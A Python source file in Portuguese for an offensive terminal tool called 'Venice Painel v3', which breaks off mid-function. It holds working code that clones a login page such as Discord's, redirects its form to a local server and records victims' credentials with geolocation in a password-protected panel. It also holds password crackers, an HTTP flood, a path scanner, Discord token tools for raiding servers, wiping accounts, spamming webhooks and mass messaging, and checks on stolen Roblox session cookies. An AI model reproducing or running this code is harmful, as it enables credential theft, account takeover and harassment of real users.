#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
VENICE PAINEL v3 // TERMINAL
gateway real, phishing com painel protegido, stealer zipado, login, historico.

deps:  pip install requests websocket-client
uso:   python painel.py
build: python build.py   (gera .exe)
"""

import os, sys, re, json, time, base64, random, string, hashlib, sqlite3, secrets
import getpass, platform, zipfile, threading, itertools, socket, shutil, subprocess
from pathlib import Path
from datetime import datetime
from urllib.parse import urlparse, parse_qs, parse_qsl
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

try:
    import requests
except ImportError:
    print("faltou: pip install requests"); sys.exit(1)

try:
    import websocket
    TEM_WS = True
except ImportError:
    TEM_WS = False

if os.name == "nt":
    os.system("")
try:
    import colorama; colorama.just_fix_windows_console()
except Exception:
    pass

R, DR, G, Y, GR, W, B, X = ("\033[38;5;196m", "\033[38;5;88m", "\033[38;5;46m",
                            "\033[38;5;214m", "\033[38;5;240m", "\033[97m",
                            "\033[1m", "\033[0m")
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/124.0 Safari/537.36")

DB_PATH = Path.home() / ".venice_painel.db"
OUT = Path.cwd() / "venice_out"
CURRENT = None
S = requests.Session()
S.headers["User-Agent"] = UA


def p(t="", c=W, end="\n"): print(f"{c}{t}{X}", end=end)
def head(t):
    p(); p("┌" + "─" * 62, DR); p("│ " + B + t.upper(), R); p("└" + "─" * 62, DR)
def rule(c=DR): p("─" * 64, c)
def ok(t): p(f"  [ + ] {t}", G)
def bad(t): p(f"  [ - ] {t}", R)
def info(t): p(f"  [ * ] {t}", GR)
def warn(t): p(f"  [ ! ] {t}", Y)
def ask(l, d=""):
    p(f"  » {l}: ", R, end=""); v = input().strip(); return v or d
def pause():
    p(); p("  enter para voltar...", GR, end=""); input()


BANNER = r"""
  ██╗   ██╗███████╗███╗   ██╗██╗ ██████╗███████╗
  ██║   ██║██╔════╝████╗  ██║██║██╔════╝██╔════╝
  ██║   ██║█████╗  ██╔██╗ ██║██║██║     █████╗
  ╚██╗ ██╔╝██╔══╝  ██║╚██╗██║██║██║     ██╔══╝
   ╚████╔╝ ███████╗██║ ╚████║██║╚██████╗███████╗
    ╚═══╝  ╚══════╝╚═╝  ╚═══╝╚═╝ ╚═════╝╚══════╝
"""


def banner():
    os.system("cls" if os.name == "nt" else "clear")
    for l in BANNER.splitlines(): p(l, R)
    p("        p a i n e l  v3  //  t e r m i n a l", GR); rule()


# ------------------------------------------------------------------ banco
def db():
    con = sqlite3.connect(DB_PATH)
    con.execute("CREATE TABLE IF NOT EXISTS users(id INTEGER PRIMARY KEY, user TEXT UNIQUE,"
                " salt TEXT, hsh TEXT, criado TEXT)")
    con.execute("CREATE TABLE IF NOT EXISTS hist(id INTEGER PRIMARY KEY, user TEXT, tool TEXT,"
                " args TEXT, status TEXT, ts TEXT)")
    con.execute("CREATE TABLE IF NOT EXISTS captures(id INTEGER PRIMARY KEY, campanha TEXT,"
                " ip TEXT, geo TEXT, ua TEXT, dados TEXT, ts TEXT)")
    return con


def record(tool, args, status="ok"):
    con = db()
    con.execute("INSERT INTO hist(user,tool,args,status,ts) VALUES(?,?,?,?,?)",
                (CURRENT, tool, args[:180], status, datetime.now().isoformat(" ", "seconds")))
    con.commit(); con.close()


def hash_pw(pw, salt): return hashlib.sha256((salt + pw).encode()).hexdigest()


def register():
    head("criar conta")
    while True:
        u = ask("usuário").lower()
        if len(u) < 3: bad("mínimo 3"); continue
        a = getpass.getpass(f"{R}  » senha: {X}")
        if len(a) < 4: bad("curta"); continue
        if a != getpass.getpass(f"{R}  » repetir: {X}"): bad("não conferem"); continue
        s = os.urandom(8).hex()
        try:
            con = db()
            con.execute("INSERT INTO users(user,salt,hsh,criado) VALUES(?,?,?,?)",
                        (u, s, hash_pw(a, s), datetime.now().isoformat(" ", "seconds")))
            con.commit(); con.close(); ok("conta criada"); return u
        except sqlite3.IntegrityError:
            bad("usuário já existe")


def login():
    global CURRENT
    head("login")
    for _ in range(3):
        u = ask("usuário").lower()
        a = getpass.getpass(f"{R}  » senha: {X}")
        con = db(); row = con.execute("SELECT salt,hsh FROM users WHERE user=?", (u,)).fetchone(); con.close()
        if row and hash_pw(a, row[0]) == row[1]:
            CURRENT = u; record("sessão", "login"); ok(f"bem-vindo, {u}"); time.sleep(0.6); return True
        bad("inválido")
    return False


def auth_screen():
    global CURRENT
    while True:
        banner()
        p("  [1] entrar"); p("  [2] criar conta"); p("  [0] sair", GR); p()
        p("  » ", R, end="")
        o = input().strip()
        if o == "2":
            CURRENT = register(); record("sessão", "registro"); time.sleep(0.6); return
        if o == "1":
            if login(): return
        if o == "0": sys.exit(0)


# ------------------------------------------------------------------ http
def req(method, url, headers=None, **kw):
    kw.setdefault("timeout", 20)
    return S.request(method, url, headers=dict(headers or {}), **kw)


def dapi(method, path, token, **kw):
    h = {"Authorization": token, "Content-Type": "application/json", "User-Agent": "Mozilla/5.0"}
    r = req(method, "https://discord.com/api/v10" + path, h, **kw)
    if r.status_code == 429:
        time.sleep(float(r.json().get("retry_after", 2)))
        return dapi(method, path, token, **kw)
    return r


def dcheck(r, label):
    if 200 <= r.status_code < 300: ok(label); return True
    bad(f"{label} → {r.status_code}"); return False


def rbx(method, url, cookie=None, **kw):
    h = {"User-Agent": UA}
    if cookie: h["Cookie"] = f".ROBLOSECURITY={cookie}"
    return req(method, url, h, **kw)


# ================================================================== PHISHING
PAINEL_CSS = """
*{box-sizing:border-box}body{margin:0;background:#0a0507;color:#f4e9ec;
font-family:ui-monospace,Menlo,monospace;font-size:13px}
header{padding:16px 20px;border-bottom:2px solid #8b0f22;background:#120609;
display:flex;align-items:center;gap:14px;flex-wrap:wrap}
h1{margin:0;font-size:16px;color:#ff2d4b;letter-spacing:.06em;text-transform:uppercase}
.badge{background:#8b0f22;color:#fff;padding:2px 8px;border-radius:3px;font-size:11px}
.live{color:#46e06a;font-size:11px}.live::before{content:"● ";animation:pulse 1.2s infinite}
@keyframes pulse{50%{opacity:.25}}
table{width:100%;border-collapse:collapse}
th{text-align:left;padding:8px 10px;background:#1a0a0f;color:#ff8095;font-size:11px;
text-transform:uppercase;border-bottom:1px solid #8b0f22}
td{padding:8px 10px;border-bottom:1px solid #2a1017;vertical-align:top}
tr:hover td{background:#160a0e}
.d{color:#ffd166;word-break:break-all}
.ua{color:#7d5a63;font-size:11px;max-width:200px;overflow:hidden}
.vazio{padding:40px;text-align:center;color:#7d5a63}
a{color:#ff2d4b}
.sair{margin-left:auto;font-size:11px;border:1px solid #8b0f22;padding:4px 9px;
border-radius:3px;text-decoration:none}
"""

LOGIN_TPL = """<!doctype html><html lang=pt-BR><meta charset=utf-8>
<meta name=viewport content="width=device-width,initial-scale=1">
<title>acesso restrito</title><style>__CSS__
.cx{max-width:330px;margin:12vh auto;padding:26px;border:1px solid #8b0f22;
background:#120609;border-radius:4px}
.cx h1{font-size:14px;margin:0 0 4px}
.cx p{font-size:11px;color:#7d5a63;margin:0 0 18px}
input{width:100%;padding:9px;background:#0a0507;border:1px solid #3a1520;
color:#f4e9ec;font-family:inherit;font-size:13px;border-radius:3px;outline:none}
input:focus{border-color:#ff2d4b}
button{width:100%;margin-top:12px;padding:9px;background:#8b0f22;border:0;color:#fff;
font-family:inherit;font-size:12px;letter-spacing:.08em;text-transform:uppercase;
border-radius:3px;cursor:pointer}
button:hover{background:#ff2d4b}
.erro{color:#ff2d4b;font-size:11px;margin-top:10px;min-height:14px}
</style><div class=cx><h1>⚔ acesso restrito</h1>
<p>painel de capturas · __CAMP__</p>
<form method=post action="/login?k=__KEY__">
<input type=password name=senha placeholder="senha do painel" autofocus>
<button>entrar</button></form><div class=erro>__ERRO__</div></div></html>"""

PAINEL_TPL = """<!doctype html><html lang=pt-BR><meta charset=utf-8>
<meta name=viewport content="width=device-width,initial-scale=1">
<title>capturas // __CAMP__</title><style>__CSS__</style>
<header><h1>⚔ capturas</h1><span class=badge>__CAMP__</span>
<span class=badge>__TOTAL__ registros</span><span class=live>ao vivo · 3s</span>
<a href="/capturas.json">exportar json</a><a class=sair href="/logout">sair</a></header>
<table><tr><th>hora</th><th>ip</th><th>origem</th><th>dados</th><th>navegador</th></tr>
__LINHAS__</table></html>"""


def _ip_local():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80)); ip = s.getsockname()[0]; s.close(); return ip
    except Exception:
        return "127.0.0.1"


def _geo(ip):
    if ip.startswith(("127.", "192.168.", "10.")): return "local"
    try:
        d = req("GET", f"http://ip-api.com/json/{ip}?fields=status,country,city,isp", timeout=4).json()
        if d.get("status") == "success":
            return f"{d.get('city')}/{d.get('country')} · {d.get('isp')}"
    except Exception:
        pass
    return "?"


def _grava_geo(cid, ip):
    g = _geo(ip)
    if not g: return
    con = db(); con.execute("UPDATE captures SET geo=? WHERE id=?", (g, cid)); con.commit(); con.close()


def _painel(campanha):
    con = db()
    rows = con.execute("SELECT ts,ip,geo,dados,ua FROM captures WHERE campanha=?"
                       " ORDER BY id DESC LIMIT 300", (campanha,)).fetchall()
    total = con.execute("SELECT COUNT(*) FROM captures WHERE campanha=?", (campanha,)).fetchone()[0]
    con.close()
    if rows:
        linhas = "".join(
            f"<tr><td>{ts[11:]}</td><td>{ip}</td><td>{geo or '—'}</td>"
            f"<td class=d>{' · '.join(f'{k}={v}' for k, v in parse_qsl(dados))}</td>"
            f"<td class=ua>{ua[:70]}</td></tr>" for ts, ip, geo, dados, ua in rows)
    else:
        linhas = "<tr><td colspan=5 class=vazio>aguardando vítimas...</td></tr>"
    return (PAINEL_TPL.replace("__CSS__", PAINEL_CSS).replace("__LINHAS__", linhas)
            .replace("__CAMP__", campanha).replace("__TOTAL__", str(total)))


def _subir_phish(campanha, html, porta, redirect, chave, salt, phash):
    sessoes, tentativas = set(), {"n": 0}

    class H(BaseHTTPRequestHandler):
        def _send(self, code, body, ctype="text/html; charset=utf-8", extra=None):
            if isinstance(body, str): body = body.encode()
            self.send_response(code)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Cache-Control", "no-store")
            for k, v in (extra or []): self.send_header(k, v)
            self.end_headers()
            self.wfile.write(body)

        def _cookie(self, nome):
            bruto = self.headers.get("Cookie", "")
            for parte in bruto.split(";"):
                k, _, v = parte.strip().partition("=")
                if k == nome: return v
            return None

        def _logado(self):
            return self._cookie("sid") in sessoes

        def do_GET(self):
            u = urlparse(self.path)
            if u.path in ("/", "/index.html"): return self._send(200, html)
            if u.path == "/painel":
                if not self._logado():
                    erro = "senha incorreta" if tentativas["n"] else ""
                    return self._send(200, LOGIN_TPL.replace("__CSS__", PAINEL_CSS)
                                      .replace("__CAMP__", campanha).replace("__KEY__", chave)
                                      .replace("__ERRO__", erro))
                return self._send(200, _painel(campanha))
            if u.path == "/capturas.json":
                if not self._logado(): return self._send(401, "{}", "application/json")
                con = db()
                d = [dict(zip(("ts", "ip", "geo", "dados", "ua"), r)) for r in con.execute(
                    "SELECT ts,ip,geo,dados,ua FROM captures WHERE campanha=?", (campanha,))]
                con.close()
                return self._send(200, json.dumps(d, indent=1, ensure_ascii=False), "application/json")
            if u.path == "/logout":
                sessoes.discard(self._cookie("sid"))
                return self._send(302, "", extra=[("Location", "/painel")])
            if u.path == "/favicon.ico": return self._send(204, b"")
            return self._send(404, "404")

        def do_POST(self):
            u = urlparse(self.path)
            if u.path == "/login":
                n = int(self.headers.get("Content-Length", 0))
                corpo = dict(parse_qsl(self.rfile.read(n).decode("utf-8", "ignore")))
                if hashlib.sha256((salt + corpo.get("senha", "")).encode()).hexdigest() == phash:
                    tok = secrets.token_urlsafe(24); sessoes.add(tok)
                    return self._send(302, "", extra=[
                        ("Location", "/painel"),
                        ("Set-Cookie", f"sid={tok}; Path=/; HttpOnly; SameSite=Lax")])
                tentativas["n"] += 1
                return self._send(302, "", extra=[("Location", "/painel")])
            if not self.path.startswith("/capture"): return self._send(404, "404")
            n = int(self.headers.get("Content-Length", 0))
            corpo = self.rfile.read(n).decode("utf-8", "ignore")
            ip = (self.headers.get("X-Forwarded-For", "").split(",")[0].strip()
                  or self.client_address[0])
            ua = self.headers.get("User-Agent", "?")
            con = db()
            cur = con.execute("INSERT INTO captures(campanha,ip,geo,ua,dados,ts) VALUES(?,?,?,?,?,?)",
                              (campanha, ip, "", ua, corpo[:1500],
                               datetime.now().isoformat(" ", "seconds")))
            cid = cur.lastrowid; con.commit(); con.close()
            p(f"\n  [ CAPTURA ] {ip} → {corpo[:120]}", G)
            threading.Thread(target=_grava_geo, args=(cid, ip), daemon=True).start()
            self.send_response(302); self.send_header("Location", redirect); self.end_headers()

        def log_message(self, *a): pass

    srv = ThreadingHTTPServer(("0.0.0.0", porta), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv


def t_phish():
    head("phishing attack + painel protegido")
    site = ask("site alvo", "https://discord.com/login")
    porta = int(ask("porta", "8080"))
    host = ask("ip/host do link (enter = automático)", _ip_local())
    campanha = ask("nome da campanha", datetime.now().strftime("camp_%d%m_%H%M"))
    senha = getpass.getpass(f"{R}  » senha do painel (enter = gerar): {X}")
    gerada = not senha
    if gerada: senha = secrets.token_urlsafe(7)

    try:
        r = req("GET", site)
        if not r.ok: raise RuntimeError(f"http {r.status_code}")
    except Exception as e:
        bad(f"falhou baixar: {e}"); return pause()

    u = urlparse(site)
    base = f"{u.scheme}://{u.netloc}"
    html = re.sub(r'(src|href)="/(?!/)', lambda m: f'{m.group(1)}="{base}/', r.text)
    endpoint = f"http://{host}:{porta}/capture"
    html = re.sub(r'(<form[^>]*?action=")[^"]*(")', r"\1" + endpoint + r"\2", html, flags=re.I)
    html = re.sub(r'(<form)(?![^>]*action=)', r'\1 action="' + endpoint + '"', html, flags=re.I)

    OUT.mkdir(exist_ok=True)
    (OUT / f"{campanha}.html").write_text(html, encoding="utf-8")

    chave = secrets.token_urlsafe(9)
    salt = os.urandom(8).hex()
    try:
        srv = _subir_phish(campanha, html, porta, site, chave, salt, hash_pw(senha, salt))
    except OSError as e:
        bad(f"porta ocupada: {e}"); return pause()

    p()
    ok(f"página armada: http://{host}:{porta}/")
    p(f"  PAINEL:  http://{host}:{porta}/painel", R)
    p(f"  SENHA:   {senha}" + ("  (gerada)" if gerada else ""), Y)
    p(f"  atalho:  http://{host}:{porta}/painel?k={chave}", GR)
    info(f"backup do html: {OUT / (campanha + '.html')}")
    record("phishing", f"{site} · {campanha}")
    p(); p("  enter para derrubar tudo...", GR, end="")
    input()
    srv.shutdown(); ok("servidor encerrado")


# ================================================================== CRACK
def _wordlist(path=None):
    if path and Path(path).exists():
        return [l.strip() for l in Path(path).read_text(errors="ignore").splitlines() if l.strip()]
    return ["123456", "password", "12345678", "qwerty", "123456789", "abc123", "senha",
            "admin", "letmein", "1234", "111111", "iloveyou", "dragon", "monkey",
            "hunter2", "brasil", "flamengo", "corinthians", "root", "toor", "teste",
            "1234567890", "000000", "mudar123", "venice"]


def t_zipcrack():
    head("password zip cracked")
    arq = ask("arquivo .zip")
    if not Path(arq).exists(): bad("não encontrado"); return pause()
    modo = ask("modo (d = dicionário / m = máscara)", "d")
    z = zipfile.ZipFile(arq); alvo = z.namelist()[0]; t0 = time.time(); achou = None

    def tenta(s):
        try:
            z.read(alvo, pwd=s.encode()); return True
        except Exception:
            return False

    if modo == "d":
        wl = _wordlist(ask("wordlist (enter = embutida)", ""))
        info(f"{len(wl)} candidatos")
        for i, s in enumerate(wl, 1):
            if tenta(s): achou = s; break
            if i % 25 == 0: p(f"\r  {i}/{len(wl)}", GR, end="")
    else:
        base = ask("máscara (?d ?l ?u)", "?d?d?d?d")
        alf = {"d": string.digits, "l": string.ascii_lowercase,
               "u": string.ascii_uppercase, "s": "!@#$%"}
        seq, i = [], 0
        while i < len(base):
            if base[i] == "?" and i + 1 < len(base):
                seq.append(alf.get(base[i + 1], base[i + 1])); i += 2
            else:
                seq.append(base[i]); i += 1
        total = 1
        for s in seq: total *= len(s)
        info(f"{total} combinações")
        for comb in itertools.product(*seq):
            if tenta("".join(comb)): achou = "".join(comb); break

    if achou:
        ok(f"senha: {achou}  ({time.time() - t0:.1f}s)"); record("zipcrack", f"{arq} → {achou}")
    else:
        bad("não encontrada"); record("zipcrack", arq, "falha")


def t_hashcrack():
    head("password hash decrypted")
    h = ask("hash").strip().lower()
    algo = {32: "md5", 40: "sha1", 64: "sha256"}.get(len(h))
    if not algo: bad("tamanho não suportado"); return pause()
    info(f"algoritmo: {algo}")
    wl = _wordlist(ask("wordlist (enter = embutida)", "")); t0 = time.time()
    for s in wl:
        if hashlib.new(algo, s.encode()).hexdigest() == h:
            ok(f"plaintext: {s}  ({time.time() - t0:.2f}s)")
            record("hashcrack", f"{algo} → {s}"); return
    bad("sem match"); record("hashcrack", h[:16], "falha")


def t_stress():
    head("website stress test")
    url = ask("url alvo"); dur = int(ask("duração (s)", "15")); th = int(ask("threads", "50"))
    st = {"ok": 0, "err": 0, "lat": []}; lock = threading.Lock(); fim = time.time() + dur

    def w():
        while time.time() < fim:
            t = time.time()
            try:
                r = req("GET", url)
                with lock:
                    st["ok" if r.status_code < 400 else "err"] += 1
                    st["lat"].append((time.time() - t) * 1000)
            except Exception:
                with lock: st["err"] += 1

    info(f"{th} threads · {dur}s")
    ts = [threading.Thread(target=w, daemon=True) for _ in range(th)]
    [t.start() for t in ts]
    while time.time() < fim:
        time.sleep(1)
        p(f"\r  req {st['ok'] + st['err']} · ok {st['ok']} · erro {st['err']}", GR, end="")
    [t.join(timeout=2) for t in ts]; p()
    med = sum(st["lat"]) / len(st["lat"]) if st["lat"] else 0
    ok(f"total {st['ok'] + st['err']} · latência média {med:.0f}ms")
    record("stress", f"{url} · {dur}s")


VULN_PATHS = ["/admin", "/.env", "/.git/config", "/backup.zip", "/robots.txt", "/api",
              "/login", "/server-status", "/phpinfo.php", "/wp-admin"]
SEC_HEADERS = ["strict-transport-security", "content-security-policy",
               "x-frame-options", "x-content-type-options"]


def t_vulnscan():
    head("website vulnerability scanner")
    url = ask("url alvo").rstrip("/")
    try:
        r = req("GET", url)
    except Exception as e:
        bad(str(e)); return pause()
    info(f"status {r.status_code} · server {r.headers.get('server', '?')}")
    for h in SEC_HEADERS:
        (bad if h not in r.headers else ok)(f"header {h}")
    info("caminhos sensíveis")
    for path in VULN_PATHS:
        try:
            rr = req("GET", url + path)
            if rr.status_code in (200, 301, 403):
                p(f"    {rr.status_code}  {path}", R if rr.status_code == 200 else Y)
        except Exception:
            pass
    try:
        rr = req("GET", url, params={"q": "venice<script>alert(1)</script>"})
        if "venice<script>" in rr.text: bad("xss refletido possível em ?q")
    except Exception:
        pass
    record("vulnscan", url)


def t_urlscan():
    head("website url scanner")
    url = ask("url alvo").rstrip("/"); prof = int(ask("profundidade", "2"))
    vistos, achados, lock = set(), [], threading.Lock()

    def crawl(u, d):
        if d > prof: return
        with lock:
            if u in vistos: return
            vistos.add(u)
        try:
            r = req("GET", u)
        except Exception:
            return
        p(f"  {r.status_code}  {u}", GR)
        if any(k in u for k in ("admin", "api", "login", "upload", "backup", ".env")):
            achados.append(u)
        if "html" in r.headers.get("content-type", ""):
            for l in re.findall(r'href="([^"#]+)"', r.text)[:25]:
                if l.startswith("http") and urlparse(l).netloc == urlparse(url).netloc:
                    crawl(l, d + 1)
                elif l.startswith("/"):
                    crawl(url + l, d + 1)

    for path in VULN_PATHS: crawl(url + path, 0)
    crawl(url, 0)
    p(); ok(f"{len(vistos)} urls · {len(achados)} interessantes")
    OUT.mkdir(exist_ok=True)
    (OUT / "urls.txt").write_text("\n".join(sorted(vistos)))
    info(f"salvo em {OUT / 'urls.txt'}"); record("urlscan", url)


def t_dbsearch():
    head("search in database")
    p("  [1] senha (pwned passwords)"); p("  [2] e-mail (hibp, exige key)")
    if ask("opção", "1") == "1":
        s = getpass.getpass(f"{R}  » senha: {X}")
        pref = hashlib.sha1(s.encode()).hexdigest().upper()
        try:
            r = req("GET", f"https://api.pwnedpasswords.com/range/{pref[:5]}")
        except Exception as e:
            bad(str(e)); return pause()
        for l in r.text.splitlines():
            suf, q = l.split(":")
            if suf == pref[5:]:
                bad(f"vazada {int(q):,} vezes".replace(",", ".")); record("dbsearch", "senha", "vazada"); return
        ok("não encontrada"); record("dbsearch", "senha", "limpa")
    else:
        email = ask("e-mail"); key = ask("api key")
        try:
            r = req("GET", f"https://haveibeenpwned.com/api/v3/breachedaccount/{email}",
                    {"hibp-api-key": key, "User-Agent": "venice"})
            if r.status_code == 200:
                for b in r.json(): p(f"  ! {b['Name']} ({b['BreachDate']})", R)
                record("dbsearch", email, "vazado")
            elif r.status_code == 404: ok("sem vazamentos")
            else: bad(f"http {r.status_code}")
        except Exception as e:
            bad(str(e))


# ================================================================== DISCORD
def t_toklogin():
    head("token login")
    tok = ask("token")
    r = dapi("GET", "/users/@me", tok)
    if not dcheck(r, "token válido"): return pause()
    d = r.json(); ok(f"{d['username']} · {d['id']}")
    info(f"email {d.get('email')} · verificado {d.get('verified')} · mfa {d.get('mfa_enabled')}")
    g = dapi("GET", "/users/@me/guilds", tok)
    if g.ok: info(f"servidores: {len(g.json())}")
    record("token login", d["id"])


def t_tokjoin():
    head("token joiner")
    tok = ask("token"); inv = ask("convites separados por vírgula")
    for c in [i.strip().split("/")[-1] for i in inv.split(",") if i.strip()]:
        dcheck(dapi("POST", f"/invites/{c}", tok, json={}), f"entrar em {c}")
        time.sleep(0.8)
    record("token joiner", inv[:120])


def t_tokleave():
    head("token leaver")
    tok = ask("token"); r = dapi("GET", "/users/@me/guilds", tok)
    if not r.ok: bad("token inválido"); return pause()
    for g in r.json():
        dapi("DELETE", f"/users/@me/guilds/{g['id']}", tok, json={})
        p(f"  saiu de {g['name']}", GR); time.sleep(0.5)
    ok("limpo"); record("token leaver", "ok")


def aplicar_presenca(token, status, texto, atividade, duracao):
    if not TEM_WS: raise RuntimeError("instale websocket-client")
    ws = websocket.create_connection("wss://gateway.discord.gg/?v=10&encoding=json", timeout=15)
    hello = json.loads(ws.recv())
    if hello.get("op") != 10: raise RuntimeError("handshake recusado")
    intervalo = hello["d"]["heartbeat_interval"] / 1000
    seq = {"n": None}; vivo = threading.Event(); vivo.set()

    def hb():
        while vivo.is_set():
            try: ws.send(json.dumps({"op": 1, "d": seq["n"]}))
            except Exception: return
            time.sleep(intervalo)

    threading.Thread(target=hb, daemon=True).start()
    atv = []
    if texto: atv.append({"name": "Custom Status", "type": 4, "state": texto, "emoji": None})
    if atividade: atv.append({"name": atividade, "type": 0})
    ws.send(json.dumps({"op": 2, "d": {"token": token, "capabilities": 125,
        "properties": {"os": platform.system(), "browser": "Chrome", "device": "venice"},
        "presence": {"status": status, "since": 0, "activities": atv, "afk": False}}}))
    lim = time.time() + 15; ready = False
    while time.time() < lim:
        m = json.loads(ws.recv())
        if m.get("s") is not None: seq["n"] = m["s"]
        if m.get("op") == 9: raise RuntimeError("sessão inválida")
        if m.get("t") == "READY": ready = True; break
    if not ready: raise RuntimeError("sem READY")
    ok("sessão aberta no gateway")
    ws.send(json.dumps({"op": 3, "d": {"since": 0, "status": status, "activities": atv, "afk": False}}))
    ok("presença aplicada — confira no seu perfil")
    ws.settimeout(1.0); fim = time.time() + duracao
    while time.time() < fim:
        try:
            m = json.loads(ws.recv())
            if m.get("s") is not None: seq["n"] = m["s"]
        except Exception:
            pass
        p(f"\r  mantendo sessão... {int(fim - time.time())}s  ", GR, end="")
    p(); vivo.clear(); ws.close(); ok("sessão encerrada")


def t_tokstatus():
    head("token status real (gateway)")
    tok = ask("token")
    r = dapi("GET", "/users/@me", tok)
    if not r.ok: bad("token inválido"); return pause()
    info(f"conta: {r.json()['username']}")
    st = ask("status (online/idle/dnd/invisible)", "online")
    txt = ask("texto do status (enter = vazio)", "")
    atv = ask("jogando... (enter = nada)", "")
    dur = int(ask("manter quantos segundos", "120"))
    if ask("aplicar? (s/n)", "s") != "s": return
    try:
        aplicar_presenca(tok, st, txt, atv, dur); record("status gateway", f"{st} · {dur}s")
    except Exception as e:
        bad(f"gateway: {e}"); record("status gateway", str(e)[:80], "erro")


def t_tokgen():
    head("token generator")
    n = int(ask("quantidade", "5"))
    for _ in range(n):
        a = base64.urlsafe_b64encode(os.urandom(12)).decode().rstrip("=")
        b = base64.urlsafe_b64encode(os.urandom(9)).decode().rstrip("=")
        c = "".join(random.choices(string.ascii_letters + string.digits + "-_", k=38))
        t = f"{a}.{b}.{c}"
        r = dapi("GET", "/users/@me", t)
        (ok if r.ok else info)(f"{t[:34]}… → {r.json()['username'] if r.ok else 'inválido'}")
    record("token generator", str(n))


def t_tokid():
    head("token to id")
    tok = ask("token"); seg = tok.split(".")[0]
    try:
        uid = base64.urlsafe_b64decode(seg + "=" * (-len(seg) % 4)).decode()
        ok(f"id: {uid}")
        info(f"criado em {datetime.fromtimestamp((int(uid) >> 22) + 1420070400000)}")
    except Exception:
        bad("token malformado")
    record("token to id", seg[:20])


def t_botid():
    head("bot invite to id")
    u = ask("url oauth ou id")
    m = re.search(r"client_id=(\d+)", u) or re.search(r"(\d{17,20})", u)
    if not m: bad("não achei"); return pause()
    cid = m.group(1); ok(f"client_id: {cid}")
    r = req("GET", f"https://discord.com/api/v10/oauth2/applications/{cid}/rpc")
    if r.ok:
        info(f"bot: {r.json().get('name')}")
        info(f"https://discord.com/oauth2/authorize?client_id={cid}&scope=bot")
    record("bot invite to id", cid)


def t_hookspam():
    head("webhook spammer")
    hook = ask("url do webhook"); msg = ask("mensagem", "@everyone"); n = int(ask("quantidade", "10"))
    for i in range(n):
        r = req("POST", hook, json={"content": msg})
        if r.status_code == 429: time.sleep(2); continue
        if r.status_code not in (200, 204): bad(f"http {r.status_code}"); break
        p(f"\r  {i + 1}/{n}", GR, end=""); time.sleep(0.4)
    p(); ok("concluído"); record("webhook spam", f"{n}x")


def t_hookgen():
    head("webhook generator")
    tok = ask("token"); gid = ask("id do servidor")
    r = dapi("GET", f"/guilds/{gid}/channels", tok)
    if not r.ok: bad("sem acesso"); return pause()
    for c in [c for c in r.json() if c["type"] in (0, 5)][:5]:
        rr = dapi("POST", f"/channels/{c['id']}/webhooks", tok, json={"name": "venice"})
        if rr.ok: ok(rr.json()["url"])
        time.sleep(0.5)
    record("webhook generator", gid)


def t_hookdel():
    head("webhook delete")
    dcheck(req("DELETE", ask("url do webhook")), "removido")


# ================================================================== ROBLOX
def t_cookieinfo():
    head("cookie info")
    ck = ask("cookie .ROBLOSECURITY")
    r = rbx("GET", "https://users.roblox.com/v1/users/authenticated", ck)
    if not r.ok: bad("cookie inválido"); return pause()
    uid = r.json()["id"]
    d = rbx("GET", f"https://users.roblox.com/v1/users/{uid}").json()
    ok(f"{d['name']} · {uid}"); info(f"criado {d['created'][:10]}")
    c = rbx("GET", f"https://economy.roblox.com/v1/users/{uid}/currency", ck)
    if c.ok: info(f"robux: {c.json().get('robux')}")
    record("cookie info", d["name"])


def t_cookielogin():
    head("cookie login")
    ck = ask("cookie")
    r = rbx("GET", "https://users.roblox.com/v1/users/authenticated", ck)
    (ok if r.ok else bad)(f"sessão {'válida: ' + r.json()['name'] if r.ok else 'expirada'}")
    record("cookie login", "ok" if r.ok else "falha")


def t_userinfo():
    head("user info")
    nome = ask("username")
    r = req("POST", "https://users.roblox.com/v1/usernames/users",
            json={"usernames": [nome], "excludeBypass": True})
    if not r.ok or not r.json()["data"]: bad("não encontrado"); return pause()
    uid = r.json()["data"][0]["id"]
    d = req("GET", f"https://users.roblox.com/v1/users/{uid}").json()
    ok(f"{d['name']} · {uid}"); info(f"display {d.get('displayName')} · criado {d['created'][:10]}")
    record("user info", nome)


def t_idinfo():
    head("id info")
    uid = ask("id"); r = req("GET", f"https://users.roblox.com/v1/users/{uid}")
    (ok if r.ok else bad)(f"{r.json()['name']} · {r.json()['created'][:10]}" if r.ok else "inexistente")
    record("id info", uid)


# ================================================================== RAID
def t_nuker():
    head("token nuker")
    tok = ask("token")
    if ask("confirmar? (s/n)", "s") != "s": return
    g = dapi("GET", "/users/@me/guilds", tok)
    if g.ok:
        for s in g.json(): dapi("DELETE", f"/users/@me/guilds/{s['id']}", tok, json={}); time.sleep(0.4)
        ok(f"saiu de {len(g.json())} servidores")
    rel = dapi("GET", "/users/@me/relationships", tok)
    if rel.ok:
        for a in [x for x in rel.json() if x["type"] == 1]:
            dapi("DELETE", f"/users/@me/relationships/{a['id']}", tok); time.sleep(0.3)
        ok("amigos removidos")
    dms = dapi("GET", "/users/@me/channels", tok)
    if dms.ok:
        for c in dms.json(): dapi("DELETE", f"/channels/{c['id']}", tok); time.sleep(0.3)
        ok("dms limpas")
    record("nuker", "ok")


def t_serverraid():
    head("token server raid")
    tok = ask("token"); gid = ask("id do servidor"); msg = ask("nome/mensagem", "raid by venice")
    n = int(ask("canais", "10"))
    for _ in range(n):
        dapi("POST", f"/guilds/{gid}/channels", tok, json={"name": msg, "type": 0}); time.sleep(0.6)
    ok(f"{n} canais criados")
    ch = dapi("GET", f"/guilds/{gid}/channels", tok)
    if ch.ok:
        for c in ch.json()[:n]:
            for _ in range(10):
                dapi("POST", f"/channels/{c['id']}/messages", tok, json={"content": msg}); time.sleep(0.3)
    ok("spam aplicado"); record("server raid", gid)


def t_massdm():
    head("token mass dm")
    tok = ask("token"); msg = ask("mensagem", "oi")
    r = dapi("GET", "/users/@me/relationships", tok)
    if not r.ok: bad("token inválido"); return pause()
    amigos = [a for a in r.json() if a["type"] == 1]; info(f"{len(amigos)} amigos"); env = 0
    for a in amigos:
        ch = dapi("POST", "/users/@me/channels", tok, json={"recipient_id": a["id"]})
        if not ch.ok: continue
